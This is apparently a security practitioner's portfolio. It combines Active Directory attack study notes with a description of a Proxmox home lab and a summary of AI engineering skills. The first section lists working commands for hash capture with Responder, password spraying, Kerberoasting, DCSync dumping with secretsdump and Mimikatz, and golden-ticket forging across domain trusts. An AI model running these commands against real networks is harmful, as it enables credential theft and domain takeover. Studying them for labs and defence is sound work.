## 8. Active Directory Enumeration & Attacks

### Initial Enumeration

**Passive host discovery:**

```bash
sudo responder -I <interface> -A    # analyze mode — no poisoning
fping -asgq 172.16.5.1-254
sudo wireshark / tcpdump            # capture ARP, MDNS packets
```

**Active scanning:**

```bash
sudo nmap -v -A -iL hosts.txt -oN host-enum
```

**Username enumeration (Kerberos pre-auth — stealthy):**

```bash
kerbrute userenum -d <domain> --dc <DC-IP> jsmith.txt -o valid_users.txt
```

---

### LLMNR / NBT-NS Poisoning (Foothold)

When a host fails DNS resolution it broadcasts via LLMNR (TCP 5355) and NBT-NS (UDP 137). An attacker can respond and capture NTLMv2 hashes.

**Capture hashes with Responder:**

```bash
sudo responder -I <interface>
# Hashes saved to: /usr/share/responder/logs/SMB-NTLMv2-SSP-<IP>.txt
```

**Crack NTLMv2 hash:**

```bash
hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt
```

---

### Password Spraying (AD)

**Enumerate password policy first:**

```bash
netexec smb <DC-IP> -u <user> -p <pass> --pass-pol
crackmapexec smb <DC-IP> -u <user> -p <pass> --pass-pol
```

**Spray from Linux:**

```bash
kerbrute passwordspray -d <domain> --dc <DC-IP> valid_users.txt <password>
netexec smb <DC-IP> -u valid_users.txt -p <password> --continue-on-success
```

**Spray from Windows:**

```powershell
# DomainPasswordSpray:
Invoke-DomainPasswordSpray -Password <password> -OutFile spray_results.txt -ErrorAction SilentlyContinue
```

---

### Credentialed Enumeration

**From Linux with BloodHound (ingestor):**

```bash
bloodhound-python -u <user> -p <pass> -ns <DC-IP> -d <domain> -c All
```

**From Linux with CME / NetExec:**

```bash
netexec smb <DC-IP> -u <user> -p <pass> --users
netexec smb <DC-IP> -u <user> -p <pass> --groups
netexec smb <DC-IP> -u <user> -p <pass> --shares
```

**From Linux with GetUserSPNs (find Kerberoastable accounts):**

```bash
GetUserSPNs.py -dc-ip <DC-IP> <domain>/<user>
```

**From Windows with PowerView:**

```powershell
Get-NetDomain
Get-NetDomainController
Get-DomainUser -Identity <username> | select samaccountname,memberof
Get-DomainGroupMember -Identity "Domain Admins" -Recurse
Find-LocalAdminAccess
```

**From Windows (Living Off the Land):**

```cmd
net user /domain
net group "Domain Admins" /domain
wmic computersystem get Name,Domain
nltest /dclist:<domain>
```

**Security controls enumeration:**

```powershell
# Check for AV / EDR:
Get-MpComputerStatus              # Windows Defender status
Get-AppLockerPolicy -Effective    # AppLocker policy
```

---

### Kerberoasting

Requests TGS tickets for SPN-enabled accounts and cracks the RC4-encrypted tickets offline.

**From Linux:**

```bash
# List kerberoastable accounts:
GetUserSPNs.py -dc-ip <DC-IP> <domain>/<user>

# Request a specific TGS:
GetUserSPNs.py -dc-ip <DC-IP> <domain>/<user> -request-user <svc-account> -outputfile tgs.txt

# Crack the ticket:
hashcat -m 13100 tgs.txt /usr/share/wordlists/rockyou.txt
```

**From Windows:**

```powershell
# Rubeus:
.\Rubeus.exe kerberoast /outfile:spns.txt

# PowerView:
Get-DomainUser -SPN | select samaccountname,serviceprincipalname
```

---

### ACL Abuse

Abusing misconfigured Access Control Entries to escalate privileges or move laterally.

**Enumerate ACLs with PowerView:**

```powershell
Find-InterestingDomainAcl -ResolveGUIDs
Get-ObjectAcl "DC=<domain>,DC=local" -ResolveGUIDs | ? { ($_.ObjectAceType -match 'Replication-Get')}
```

**Check if a user has DCSync rights:**

```powershell
$sid = (Get-DomainUser -Identity <user>).objectsid
Get-ObjectAcl "DC=<domain>,DC=local" -ResolveGUIDs | ? { ($_.ObjectAceType -match 'Replication-Get')} | ?{$_.SecurityIdentifier -match $sid}
```

**Common abusable ACE rights:**

|Right|Abuse|
|---|---|
|`GenericAll`|Full control — change password, add to groups|
|`GenericWrite`|Write attributes — set SPN for Kerberoasting|
|`WriteOwner`|Take ownership of the object|
|`WriteDACL`|Modify ACL — grant yourself more rights|
|`ForceChangePassword`|Reset user password without knowing current|
|`DS-Replication-Get-Changes-All`|DCSync attack|

---

### DCSync

Impersonate a Domain Controller to pull NTLM hashes for any user, including `krbtgt`.

**With secretsdump.py (requires DS-Replication rights):**

```bash
secretsdump.py -outputfile hashes -just-dc <domain>/<user>@<DC-IP>
secretsdump.py -just-dc-user administrator <domain>/<user>@<DC-IP>
```

**With Mimikatz (run as a user with replication rights):**

```cmd
runas /netonly /user:<domain>\<user> powershell
# In new PS window:
.\mimikatz.exe
privilege::debug
lsadump::dcsync /domain:<domain> /user:<domain>\administrator
```

---

### Domain Trust Attacks

**Enumerate trusts:**

```powershell
Get-DomainTrust
Get-DomainTrustMapping
```

**Child → Parent trust escalation (ExtraSids attack):**

```bash
# Get krbtgt hash of child domain via DCSync:
secretsdump.py <child-domain>/<user>@<child-DC-IP> -just-dc-user <child-domain>/krbtgt

# Get Enterprise Admin SID:
Get-DomainGroup -Domain <parent-domain> -Identity "Enterprise Admins" | select distinguishedname,objectsid

# Forge Golden Ticket with ExtraSids:
.\mimikatz.exe
kerberos::golden /user:Administrator /domain:<child-domain> /sid:<child-domain-SID> /krbtgt:<hash> /sids:<enterprise-admin-SID> /ptt
```

**From Linux using Impacket:**

```bash
raiseChild.py -target-exec <parent-DC-IP> <child-domain>/<user>
```

**Cross-forest trust abuse:**

```bash
# Enumerate foreign group membership:
Get-DomainForeignGroupMember -Domain <target-domain>

# Use BloodHound to map trust paths
```

---

### Bleeding Edge Vulnerabilities (Key Concepts Studied)

- **PrintNightmare (CVE-2021-1675/34527)** — Abuses Windows Print Spooler for remote code execution and local privilege escalation
- **Shadow Credentials** — Abusing `msDS-KeyCredentialLink` attribute to obtain a TGT for a user
- **noPac (CVE-2021-42278/42287)** — Machine account name spoofing to impersonate a DC and gain domain admin

---

### Privileged Access & Defensive Awareness

**Privileged groups to target:**

|Group|Access Level|
|---|---|
|Domain Admins|Full domain control|
|Enterprise Admins|Full forest control|
|Schema Admins|Modify AD schema|
|Account Operators|Manage non-privileged accounts|
|Backup Operators|Read all files, log on locally to DCs|
|Print Operators|Load drivers, log on to DCs|
|Server Operators|Manage domain servers|

**Key defensive considerations studied:**

- LAPS (Local Administrator Password Solution) — prevents PtH across workstations
- Protected Users security group — prevents NTLM, credential caching, and Kerberos delegation
- PAW (Privileged Access Workstations) — dedicated admin workstations
- Tiered administration model — separates user, workstation, server, and DC admin tiers

---

## 🏗️ Advanced Cybersecurity Home Lab (Proxmox)

Built a multi-VLAN, enterprise-grade cybersecurity lab on a bare-metal **Proxmox VE** Type-1 hypervisor, simulating a realistic corporate network for hands-on offensive and defensive security practice across the full attack-defend lifecycle.

---

### Infrastructure

|Component|Details|
|---|---|
|**Hypervisor**|Proxmox VE (Type-1 bare-metal) with Open vSwitch (OVS)|
|**Firewall / Router**|pfSense — WAN + 3 segmented LAN interfaces|
|**Domain Controller**|Windows Server 2025 — Active Directory, DNS, DHCP|
|**Workstations**|2× Windows 11 Enterprise (domain-joined)|
|**Blue Team Platform**|Kali Purple (VLAN 20 — SOC/defender network)|
|**Red Team Platform**|Kali Linux (VLAN 30 — isolated attack network)|

---

### Network Architecture

Three isolated VLANs enforced at the OVS layer and routed through pfSense, ensuring clean separation between corporate, security operations, and attack traffic.

|VLAN|Subnet|Purpose|
|---|---|---|
|VLAN 10|`10.0.1.0/24`|Corporate LAN — AD, Windows workstations, DC|
|VLAN 20|`10.0.2.0/24`|Security Operations — SIEM, EDR, threat hunting|
|VLAN 30|`10.0.3.0/24`|Attack Network — isolated red team platform|

---

### Security Stack Deployed

#### 🔵 Endpoint Telemetry — Sysmon

Deployed **Microsoft Sysinternals Sysmon** across all Windows endpoints and the domain controller with a hardened configuration to generate high-fidelity process, network, file, and registry telemetry.

- Captures: process creation (Event ID 1), network connections (3), file creation (11), registry modifications (13), LSASS access (10), DNS queries (22), and more
- Feeds structured event logs into the SIEM pipeline for detection rule development and threat hunting exercises

---

#### 🟡 SIEM — Wazuh

Deployed **Wazuh** as the central SIEM and security monitoring platform on the Kali Purple (VLAN 20) node.

- Installed Wazuh Manager, Indexer, and Dashboard as a single-node deployment
- Enrolled all Windows VMs and the Domain Controller as **Wazuh Agents**
- Configured log ingestion from Windows Event Logs and Sysmon
- Built detection rules and alerts for common attack techniques (credential dumping, lateral movement, privilege escalation)
- Used the Wazuh dashboard for real-time alert triage, rule tuning, and security event investigation

---

#### 🟠 DFIR / Threat Hunting — Velociraptor

Deployed **Velociraptor** as the digital forensics and incident response (DFIR) platform, enabling live endpoint investigation and threat hunting at scale.

- Configured Velociraptor Server on the security operations node (VLAN 20)
- Enrolled all Windows endpoints as **Velociraptor Clients**
- Used **VQL (Velociraptor Query Language)** to hunt for IOCs across endpoints simultaneously
- Executed built-in artefact collections: process memory, running services, scheduled tasks, prefetch files, recently accessed files, and registry hives
- Simulated incident response workflows — triage → artefact collection → timeline reconstruction

---

### Infrastructure Skills Demonstrated

- Bare-metal hypervisor installation and VM provisioning (Windows, Linux, pfSense)
- VirtIO paravirtualized driver integration for storage and networking
- Software-defined networking with OVS bridges and 802.1Q VLAN tagging
- pfSense DHCP scope configuration and inter-VLAN routing policy
- SPICE remote display protocol for optimised VM console access
- Active Directory deployment — domain, users, groups, and GPO configuration
- Domain-joining workstations and enforcing group policy
- Full security stack deployment: **Sysmon → Wazuh → Velociraptor**
- Simulated real-world attack scenarios and practised detection, triage, and response using the deployed tooling

---


# Technical Skills — Artificial Intelligence

The following technical skills were developed and applied during the engineering of a voice-activated, multi-GPU Intelligent Tutoring System (project under NDA). Each section reflects hands-on, production-validated knowledge extracted from the project's architecture. Skills are organized by engineering domain and focus on the high-level architectures, frameworks, and logic structures utilized to build the system.

## Table of Contents
1. [Large Language Model (LLM) Engineering & Deployment](#1-large-language-model-llm-engineering--deployment)
2. [Voice AI & Audio Processing Pipeline](#2-voice-ai--audio-processing-pipeline)
3. [Backend API Development & State Management](#3-backend-api-development--state-management)
4. [Edge AI & NLP Intent Classification](#4-edge-ai--nlp-intent-classification)
5. [Advanced Prompt Engineering & Algorithmic Routing](#5-advanced-prompt-engineering--algorithmic-routing)
6. [Persistent Memory & Data Engineering](#6-persistent-memory--data-engineering)
7. [Computer Vision & Real-Time Tracking Pipeline](#7-computer-vision--real-time-tracking-pipeline)

---

### 1. Large Language Model (LLM) Engineering & Deployment
**Hugging Face Transformers | PyTorch | CUDA**

Proficient in deploying and inferencing open-source foundation models in a local, high-performance computing environment. Able to optimize VRAM utilization, orchestrate multi-GPU distribution, and enforce strict generation constraints.
* **Multi-GPU Orchestration:** Implemented automated tensor distribution to efficiently split massive model weights across an 8-GPU server array.
* **Memory Optimization:** Utilized precision quantization techniques (`torch.bfloat16`) to halve the memory footprint while retaining inference accuracy.
* **Inference Control:** Built custom heuristic stopping criteria to forcefully halt text generation at natural sentence boundaries, preventing "run-on" model hallucinations.
* **Asynchronous Execution:** Wrapped synchronous generation blocks in asynchronous thread-pooling loops to prevent the LLM from blocking the main API thread during high-latency generation.

### 2. Voice AI & Audio Processing Pipeline
**Whisper STT | SpeechRecognition | pyttsx3**

Architected a "perpetually-on" ambient audio client capable of handling dynamic real-world environments without user frustration. 
* **Acoustic Trigger Optimization:** Engineered phonetic fallback logic to capture trigger-words across diverse accents and speech-to-text misinterpretations.
* **Cloud-Accelerated STT:** Integrated high-speed audio transcription APIs for sub-second, highly accurate voice-to-text conversion.
* **ASR Artifact Mitigation:** Developed semantic blacklist logic to detect and drop pure-silence hallucinations inherent to specific STT models (e.g., dropping phantom closed-captioning artifacts).
* **Dynamic Listening Windows:** Programmed custom timestamp-based sliding timers, allowing multi-turn conversations without forcing the user to repeatedly trigger the wake-word.

### 3. Backend API Development & State Management
**FastAPI | Pydantic | Uvicorn**

Built a robust, asynchronous REST API to serve as the central orchestrator between the audio client, the LLM, and the database.
* **Contextual State Management:** Designed an API that tracks shifting user states (e.g., transitioning between informational delivery and assessment modes), dynamically altering the backend routing logic based on the conversational phase.
* **Data Validation:** Utilized strict schema validation decorators to enforce allowed API parameters, ensuring robust payload handling.
* **Resource Management:** Offloaded VRAM garbage collection and session cleanup routines to asynchronous background tasks, ensuring zero latency for the end-user.

### 4. Edge AI & NLP Intent Classification
**Small Language Models (SLMs) | Local NLP Filtering**

Implemented edge-computing strategies to reduce cloud API compute costs and eliminate false system triggers from background noise.
* **Local Intent Pre-processing:** Deployed lightweight zero-shot classification models locally on the client machine to act as a primary NLP filter.
* **Semantic Noise Dropping:** Configured the local model to analyze incoming audio transcriptions in real-time, assigning confidence scores to distinguish "actual domain-specific inquiries" from "casual background chatter," silently dropping the latter before it consumes server compute.

### 5. Advanced Prompt Engineering & Algorithmic Routing
**Context Injection | Behavioral Prompting | Multimodal Logic**

Demonstrated advanced mastery of guiding LLM behavior through dynamic, multi-layered system prompts to create a structured educational AI rather than an open-ended chatbot.
* **Dynamic Intent Routing:** Engineered logic to intercept specific user intents and dynamically restructure the LLM's system instructions on the fly, transitioning the model between instructional states and objective assessment states.
* **Bias-Mitigated Evaluation:** Built constraint frameworks that force the LLM to objectively analyze user inputs, correct misconceptions without conversational sycophancy, and output deterministic evaluation flags for backend parsing.
* **Multimodal Context Integration:** Hooked the prompt pipeline to read real-time computer vision outputs (via local object detection logs), giving the LLM spatial awareness of objects the user is physically interacting with in XR/wearable environments.

### 6. Persistent Memory & Data Engineering
**JSON | File I/O | Context Window Optimization**

Solved the "Context Window" limitations of LLMs by decoupling long-term data storage from short-term prompt memory.
* **Persistent Session Logging:** Engineered backend logic to continuously append user conversation logs to dedicated persistent profiles on the server disk.
* **Context Shielding:** Implemented dynamic array slicing techniques to ensure that while the database stores infinite history, the active LLM prompt is strictly capped at recent interactions, preventing Out-of-Memory (OOM) crashes and maintaining high-speed inference.
* **Adaptive Progression Tracking:** Built logic to automatically update quantitative user profiles based on real-time algorithmic evaluations, enabling dynamic difficulty scaling and targeted repetition for future interactions.

### 7. Computer Vision & Real-Time Tracking Pipeline
**Ultralytics YOLO | MediaPipe | OpenCV | Flask**

Engineered a low-latency, multi-model computer vision pipeline capable of capturing, analyzing, and broadcasting live visual data to bridge physical user environments with the NLP backend.
* **Multi-Model Inference Architecture:** Architected a concurrent processing loop that runs Google’s MediaPipe (for complex skeletal hand-tracking and kinematic landmark detection) alongside a custom-trained Ultralytics YOLO model (for domain-specific object detection) on a unified frame state.
* **Dynamic ROI Screen Scraping:** Bypassed restrictive hardware APIs by developing a dynamic screen-capture engine. Utilized coordinate-based Region of Interest (ROI) extraction to isolate specific mirrored application windows, drastically reducing the pixel-processing overhead fed into the neural networks.
* **Hardware-Accelerated Processing:** Configured PyTorch environments to dynamically assign tensor calculations to CUDA-enabled GPUs, ensuring the YOLO inference engine maintained high framerates without thermal throttling or bottlenecking the main execution thread.
* **Live Telemetry & MJPEG Streaming:** Developed a multithreaded Flask web application to encode processed OpenCV matrices (BGR to RGB) into JPEG byte streams. Broadcasted the annotated feed via HTTP multipart responses, allowing remote, low-latency monitoring of the AI's visual field.
* **Visual Annotation & Data Extraction:** Utilized OpenCV to programmatically superimpose bounding boxes, confidence scores, and multi-point hand connections directly onto the live feed, while simultaneously extracting the raw classification strings for downstream processing and Inter-Process Communication (IPC).
